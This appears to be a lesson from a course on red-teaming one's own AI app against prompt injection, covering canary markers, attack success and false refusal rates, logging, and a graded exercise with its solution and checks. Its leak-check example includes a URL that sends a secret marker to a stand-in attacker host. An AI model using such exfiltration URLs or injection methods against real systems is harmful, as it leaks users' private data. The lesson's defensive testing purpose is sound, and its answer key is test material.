---
title: Testing your own defences
minutes: 10
keywords: red team red teaming attack success rate ASR false refusal over-refusal false positive security testing logging audit monitoring canary
---

A defence that you never attacked is a guess. It may also block honest users, and you would not know.

**Red teaming** means attacking a system on purpose to find its weak points before someone else does. Run a small set of tests after every change.

## Stay within the rules

Test only systems that you own or have written permission to test. Check the terms of your model provider too. Use a separate copy with **invented data** and **fake tools**: a test email should land in a test outbox, never with a real person.

## Build a small suite

1. Take the paths from your threat model. For each one, write the harm as something that code can check, such as "an email went to an address that is not allowed".
2. Put a harmless marker in the fake private data, for example `TEST-SECRET-41`. If it appears in the outbox or in a web request, data got out.
3. Write a few attacks for each path, in different words and places: an email, a file, a web page.
4. Add **normal requests**, including some that look suspicious but are fine, such as "Summarise this article about phishing".
5. Run each case several times, because results vary.

The check for a leak is ordinary code. Here `outbox` and `web_requests` are lists of text that your fake tools recorded:

```python run
MARKER = "TEST-SECRET-41"

def leaked(outbox, web_requests):
    return any(MARKER in item for item in outbox + web_requests)

print(leaked([], ["https://attacker.test/a.png?d=TEST-SECRET-41"]))
print(leaked(["Your order is on its way."], []))
print(leaked(["Code: " + MARKER[::-1]], []))   # spelled backwards
```

The third line is a leak, and the check misses it. Extend `leaked` so that it also finds the reversed marker. You will never think of every form, so also flag every message to an address that is not allowed.

```check
One attack works in 1 of 5 runs. A colleague wants to count it as blocked, because it usually fails. What do you say?
- [ ] Agree, because 80% is a good result
- [ ] Agree, if the sixth run also fails
- [x] Fix it, because an attacker can simply try again
- [ ] Remove it, because its result is not stable
> At 20% for each try, 10 independent tries succeed at least once in 89% of cases. Repetition costs an attacker almost nothing.
```

## Report two numbers

- **Attack success rate**: the share of attack runs in which the harm really happened.
- **False refusal rate**: the share of normal runs that were wrongly blocked or refused.

One without the other misleads. An app that refuses everything has an attack success rate of 0%, and no users.

## Worked example

You run 40 attacks and 50 normal requests on three versions:

| Version | Attacks that succeed | Normal requests refused |
|---|---|---|
| No defence | 12 of 40 = **30%** | 1 of 50 = **2%** |
| Strict filter | 2 of 40 = **5%** | 9 of 50 = **18%** |
| Fewer tools and an allow-list | 2 of 40 = **5%** | 2 of 50 = **4%** |

The last two look equally safe, but the filter annoys far more users. Choose the third version, and then read the 2 attacks that still worked.

Even 0 of 40 would not mean "safe". Suppose an attack really works in some small share of tries. How often would a test of 40 runs show nothing at all?

```python run
runs = 40

for works in (0.01, 0.03, 0.05, 0.09, 0.20):
    unseen = (1 - works) ** runs
    print(f"works in {works:.0%} of tries: {unseen:.0%} of tests show 0 of {runs}")
```

An attack that works in 3% of tries stays hidden in 3 of 10 such tests. Wilson's method, a standard way to put a range around a percentage, gives a 95% interval that reaches about **9%** for 0 of 40. It covers only attacks like the ones you tried. Before you answer the next question, set `runs` to 400.

```check
You run ten times as many attacks of the same kind, and 0 of 400 succeed. Roughly where does the upper end of the interval move?
- [ ] It stays at 9%
- [x] To about 1%
- [ ] To exactly 0%
- [ ] To about 3%
> With no successes, ten times the runs makes the upper end almost ten times smaller. It never reaches 0, and it still says nothing about new kinds of attack.
```

## Log what you need

For each request, record where each text came from, every tool call with its arguments, what was blocked and who approved what. Blocked calls matter: a series of them may be an attacker who is still practising. Logs can contain private data, so hide secrets, limit who can read them and delete them after a fixed time.

## Common mistakes

- Counting a rude answer as a successful attack, or a polite one as safe. Check what happened, not how it sounded.
- Using only famous attack phrases. Ask a colleague who knows your defences to try to get around them.
- Running the suite once. Run it again after each change of prompt, model or tool.

## What the research shows

The AgentDojo paper (2024) compared defences for one model. An attack detector cut attack success from about **58%** to **8%**, but the share of normal tasks solved fell from **69%** to **41%**, because it raised too many false alarms. Choosing the needed tools before reading any data reached about **7%** and still solved **73%**. Those are results for one older model and fixed attacks, so measure your own app.

# Objectives

- write a test whose result code can check
- compute the attack success rate and the false refusal rate
- compare two defences using both numbers

# Exercise

Write `report(runs)`. Each run is a dictionary with three booleans: `attack`, `harm` (did the harm happen?) and `refused`. Return a dictionary with two whole percentages, rounded with `round`: `"attack_success"` is the share of harmful runs among the attacks, and `"false_refusal"` the share of refused runs among the normal requests. Use `None` for a group with no runs, because 0 would claim that you tested it.

```python starter
def report(runs):
    # Each rate needs its own group of runs
    def percent(key):
        return round(100 * sum(run[key] for run in runs) / len(runs))

    return {"attack_success": percent("harm"), "false_refusal": percent("refused")}
```

```python solution
def percent(group, key):
    if not group:
        return None
    return round(100 * sum(run[key] for run in group) / len(group))

def report(runs):
    attacks = [run for run in runs if run["attack"]]
    normal = [run for run in runs if not run["attack"]]
    return {
        "attack_success": percent(attacks, "harm"),
        "false_refusal": percent(normal, "refused"),
    }
```

```python checks
report([{"attack": True, "harm": True, "refused": False}, {"attack": True, "harm": False, "refused": True}, {"attack": False, "harm": False, "refused": False}])  # => {"attack_success": 50, "false_refusal": 0}
report([{"attack": True, "harm": False, "refused": True}, {"attack": False, "harm": False, "refused": True}, {"attack": False, "harm": False, "refused": False}, {"attack": False, "harm": False, "refused": False}])  # => {"attack_success": 0, "false_refusal": 33}
report([{"attack": False, "harm": False, "refused": True}])  # => {"attack_success": None, "false_refusal": 100}
```

# Hints

- The two rates divide by different numbers. Split the runs into attacks and normal requests first.
- Write one helper that takes a group and the name of a field, and returns the percentage of runs where that field is true. `sum` counts booleans, because `True` is 1.
- In the helper, return `None` when the group is empty, before you divide. Do not write `rate or None` at the end: a real rate of 0 would also become `None`.

# Learn more

- video | [Red Team an AI App with Promptfoo](https://www.youtube.com/watch?v=e7MlDhfN22s) | Promptfoo | A test of a demo payment assistant. At 11:20: correcting a false alarm. The speaker works for the company that makes the tool.
- read | [AgentDojo](https://arxiv.org/abs/2406.13352) | Debenedetti et al. | The source of the figures, and a public test environment for agents.
- read | [Prompt injection is not SQL injection](https://www.ncsc.gov.uk/blog-post/prompt-injection-is-not-sql-injection) | UK National Cyber Security Centre | Why the risk remains, and what to log.
